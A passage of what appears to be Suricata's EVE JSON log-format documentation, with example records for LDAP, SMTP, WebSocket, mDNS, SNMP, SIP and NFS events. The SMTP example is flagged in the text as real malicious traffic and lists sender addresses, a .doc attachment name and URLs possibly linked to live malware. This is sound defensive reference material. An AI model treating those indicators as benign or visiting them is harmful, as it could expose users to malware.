                   "1.2.840.113556.1.4.473",
                   "1.2.840.113556.1.4.528",
                   "1.2.840.113556.1.4.417",
                   "1.2.840.113556.1.4.619",
                   "1.2.840.113556.1.4.841",
                   "1.2.840.113556.1.4.529",
                   "1.2.840.113556.1.4.805",
                   "1.2.840.113556.1.4.521",
                   "1.2.840.113556.1.4.970",
                   "1.2.840.113556.1.4.1338",
                   "1.2.840.113556.1.4.474",
                   "1.2.840.113556.1.4.1339",
                   "1.2.840.113556.1.4.1340",
                   "1.2.840.113556.1.4.1413",
                   "2.16.840.1.113730.3.4.9",
                   "2.16.840.1.113730.3.4.10",
                   "1.2.840.113556.1.4.1504",
                   "1.2.840.113556.1.4.1852",
                   "1.2.840.113556.1.4.802",
                   "1.2.840.113556.1.4.1907",
                   "1.2.840.113556.1.4.1948",
                   "1.2.840.113556.1.4.1974",
                   "1.2.840.113556.1.4.1341",
                   "1.2.840.113556.1.4.2026",
                   "1.2.840.113556.1.4.2064",
                   "1.2.840.113556.1.4.2065",
                   "1.2.840.113556.1.4.2066"
                 ]
               },
               {
                 "type": "supportedLDAPVersion",
                 "values": [
                   "3",
                   "2"
                 ]
               },
               {
                 "type": "supportedLDAPPolicies",
                 "values": [
                   "MaxPoolThreads",
                   "MaxDatagramRecv",
                   "MaxReceiveBuffer",
                   "InitRecvTimeout",
                   "MaxConnections",
                   "MaxConnIdleTime",
                   "MaxPageSize",
                   "MaxQueryDuration",
                   "MaxTempTableSize",
                   "MaxResultSetSize",
                   "MinResultSets",
                   "MaxResultSetsPerConn",
                   "MaxNotificationPerConn",
                   "MaxValRange"
                 ]
               },
               {
                 "type": "supportedSASLMechanisms",
                 "values": [
                   "GSSAPI",
                   "GSS-SPNEGO",
                   "EXTERNAL",
                   "DIGEST-MD5"
                 ]
               },
               {
                 "type": "dnsHostName",
                 "values": [
                   "Trademe-DC.trademe.net"
                 ]
               },
               {
                 "type": "ldapServiceName",
                 "values": [
                   "trademe.net:trademe-dc$@TRADEME.NET"
                 ]
               },
               {
                 "type": "serverName",
                 "values": [
                   "CN=TRADEME-DC,CN=Servers,CN=Default-First-Site-Name,CN=Sites,CN=Configuration,DC=trademe,DC=net"
                 ]
               },
               {
                 "type": "supportedCapabilities",
                 "values": [
                   "1.2.840.113556.1.4.800",
                   "1.2.840.113556.1.4.1670",
                   "1.2.840.113556.1.4.1791",
                   "1.2.840.113556.1.4.1935",
                   "1.2.840.113556.1.4.2080"
                 ]
               }
             ]
           }
         },
         {
           "operation": "search_result_done",
           "search_result_done": {
             "result_code": "success",
             "matched_dn": "",
             "message": ""
           }
         }
       ]
     }
   }

.. raw:: html

   </details>

.. _eve-format-smtp:

Event type: SMTP
----------------

SMTP JSON log example
~~~~~~~~~~~~~~~~~~~~~

.. warning::

   The example below is taken from real, publicly available malicious
   traffic. Domain names, IP addresses, URLs, file names and other values
   in it may be associated with live malware. Handle with caution and do
   not visit, resolve or download any of them.

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"smtp"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"smtp"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2020-12-29T19:35:10.217607+0100",
     "flow_id": 1480289785432139,
     "pcap_cnt": 10976370,
     "event_type": "smtp",
     "src_ip": "10.12.29.101",
     "src_port": 61935,
     "dest_ip": "192.185.90.171",
     "dest_port": 25,
     "proto": "TCP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:PVOWU4zgUBh2R3luN4InFJQXa3c=",
     "tx_id": 2,
     "smtp": {
       "helo": "[10.0.0.5]",
       "mail_from": "<sbs@blackstonepower.com.sg>",
       "rcpt_to": [
         "<newsletter@holzland.de>"
       ]
     },
     "email": {
       "from": "\"Info\" <sbs@blackstonepower.com.sg>",
       "to": [
         "\"HolzLand GmbH\" <newsletter@holzland.de>"
       ],
       "status": "PARSE_DONE",
       "attachment": [
         "REP aE00069399617.doc"
       ],
       "url": [
         "schemas.openxmlformats.org/drawingml/2006/main",
         "p.newslettertogo.com/f3q8rjd3-ftnrkg6b-ni=\r\n",
         "p.newslettertogo.com/f3q8rjd3-ftnrkg6b-kf3zcd2u-13d=\r\n",
         "p.newslettertogo.com/f3q8rjd3-ftnrkg6b-gl8qidva-5cw)",
         "p.news=\r\n",
         "p.newslettertogo.com=\r\n",
         "p.newslettertogo.com/f3q8rjd3-ftnrk=\r\n",
         "p.newslettertogo.com/f3q8rjd3-ftnrkg6b-xbr8hpli-12=\r\n",
         "p.newslettertogo.com/f3q8rjd3-ftnrkg6b-va=\r\n",
         "p.newslettertogo.com/f3q8rjd3-ftnrk=\r\n",
         "p.newslettertogo.com/f3q8rjd3-ftnrkg6b-nm=\r\n",
         "p.newslettertogo.com/f3q8rjd3-ftnrkg6b-if3=\r\n",
         "p.newslettertogo.com/f3q8rjd3-ftnrkg6b-eq5=\r\n",
         "p.newslettertogo.com/f3q8rjd3-ftnrkg6b-cb3g=\r\n",
         "p.newslettertogo.com/f3q8rjd3-ftnrkg6b-ae15slg=\r\n"
       ],
       "subject_md5": "916657f17039f0aa894331c47e48b7f9"
     }
   }

.. raw:: html

   </details>

.. _eve-format-websocket:

Event type: WebSocket
---------------------

WebSocket JSON log example
~~~~~~~~~~~~~~~~~~~~~~~~~~

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"websocket"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"websocket"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2019-10-25T21:01:18.160145+0200",
     "flow_id": 1922202344284386,
     "pcap_cnt": 7582140,
     "event_type": "websocket",
     "src_ip": "95.217.5.23",
     "src_port": 80,
     "dest_ip": "10.0.0.101",
     "dest_port": 49253,
     "proto": "TCP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "metadata": {
       "flowbits": [
         "min.gethttp"
       ]
     },
     "community_id": "1:f2TnD7dKUmySdaDN4tv/TKlLic8=",
     "websocket": {
       "fin": true,
       "mask": 8828317,
       "opcode": "binary"
     }
   }

.. raw:: html

   </details>

.. _eve-format-mdns:

Event type: mDNS
----------------

mDNS JSON log example
~~~~~~~~~~~~~~~~~~~~~

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"mdns"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"mdns"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2018-12-11T00:09:38.946611+0100",
     "flow_id": 318406885179471,
     "pcap_cnt": 5124039,
     "event_type": "mdns",
     "src_ip": "10.101.12.1",
     "src_port": 5353,
     "dest_ip": "224.0.0.251",
     "dest_port": 5353,
     "proto": "UDP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:anE74Dp3QbwthfMr1rx+KH9mNLQ=",
     "mdns": {
       "type": "response",
       "id": 0,
       "flags": [
         "aa"
       ],
       "opcode": 0,
       "rcode": 0,
       "answers": [
         {
           "rrname": "SJCMAC99F0G8WN._device-info._tcp.local",
           "txt": [
             "model=MacBookPro11,4",
             "osxvers=17"
           ]
         },
         {
           "rrname": "_rfb._tcp.local",
           "ptr": "SJCMAC99F0G8WN._rfb._tcp.local"
         }
       ],
       "additionals": [
         {
           "rrname": "SJCMAC99F0G8WN._rfb._tcp.local",
           "txt": [
             ""
           ]
         },
         {
           "rrname": "SJCMAC99F0G8WN._rfb._tcp.local",
           "srv": {
             "priority": 0,
             "weight": 0,
             "port": 5900,
             "name": "SJCMAC99F0G8WN.local"
           }
         },
         {
           "rrname": "SJCMAC99F0G8WN.local",
           "a": "10.101.12.1"
         },
         {
           "rrname": "SJCMAC99F0G8WN._rfb._tcp.local",
           "nsec": "\\xc0o\u0000\u0005\u0000\u0000\\x80\u0000@"
         },
         {
           "rrname": "SJCMAC99F0G8WN.local",
           "nsec": "\\xc0\\x9f\u0000\u0001@"
         }
       ]
     }
   }

.. raw:: html

   </details>

.. _eve-format-snmp:

Event type: SNMP
----------------

SNMP JSON log example
~~~~~~~~~~~~~~~~~~~~~

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"snmp"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"snmp"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2021-12-11T15:04:42.239174+0100",
     "flow_id": 745771593427510,
     "pcap_cnt": 13979784,
     "event_type": "snmp",
     "src_ip": "184.105.139.68",
     "src_port": 55654,
     "dest_ip": "198.71.247.91",
     "dest_port": 161,
     "proto": "UDP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:OZ1dwypTGsJ3OIbfBeFS5/ZS/Hs=",
     "snmp": {
       "version": 2,
       "pdu_type": "get_request",
       "vars": [
         "1.3.6.1.2.1.1.1.0",
         "1.3.6.1.2.1.1.3.0",
         "1.3.6.1.2.1.4.3.0",
         "1.3.6.1.2.1.4.10.0"
       ],
       "community": "public"
     }
   }

.. raw:: html

   </details>

.. _eve-format-sip:

Event type: SIP
---------------

SIP JSON log example
~~~~~~~~~~~~~~~~~~~~

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"sip"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"sip"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2022-09-07T21:32:13.526969+0200",
     "flow_id": 1418890433472506,
     "pcap_cnt": 16804727,
     "event_type": "sip",
     "src_ip": "62.210.6.91",
     "src_port": 4040,
     "dest_ip": "162.0.237.236",
     "dest_port": 5060,
     "proto": "UDP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:bVyGfoHPk70+K6MVg6aMasAIsMg=",
     "sip": {
       "method": "INVITE",
       "uri": "sip:+972567100000@162.0.237.236",
       "version": "SIP/2.0",
       "sdp": {
         "origin": "8001 16264 18299 IN IP4 0.0.0.0",
         "session_name": "SIP Call",
         "connection_data": "IN IP4 0.0.0.0",
         "time_descriptions": [
           {
             "time": "0 0"
           }
         ],
         "media_descriptions": [
           {
             "media": "audio 25282 RTP/AVP 0 101",
             "attributes": [
               "rtpmap:0 pcmu/8000",
               "rtpmap:101 telephone-event/8000",
               "fmtp:101 0-11"
             ]
           }
         ]
       },
       "request_line": "INVITE sip:+972567100000@162.0.237.236 SIP/2.0"
     }
   }

.. raw:: html

   </details>

.. _eve-format-nfs:

Event type: NFS
---------------

NFS JSON log example
~~~~~~~~~~~~~~~~~~~~

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"nfs"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"nfs"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2023-03-18T02:10:33.623305+0100",
     "flow_id": 489477359889495,
     "event_type": "nfs",
     "src_ip": "10.3.18.101",
     "src_port": 902,
     "dest_ip": "10.3.18.18",
     "dest_port": 2049,
     "proto": "TCP",
     "ip_v": 4,
     "pkt_src": "stream (flow timeout)",
     "community_id": "1:KdW6CUS7aT/nFLVKqaPy/yM7TeM=",
     "rpc": {
       "xid": 24,
       "status": "ACCEPTED",
       "auth_type": "UNIX",
       "creds": {
         "machine_name": "unknown",
         "uid": 0,
         "gid": 0
       }
     },
     "nfs": {
       "version": 3,
       "procedure": "ACCESS",
       "filename": "",
       "id": 1,
       "file_tx": false,
       "type": "response",
       "status": "OK"
     }
   }

.. raw:: html

   </details>
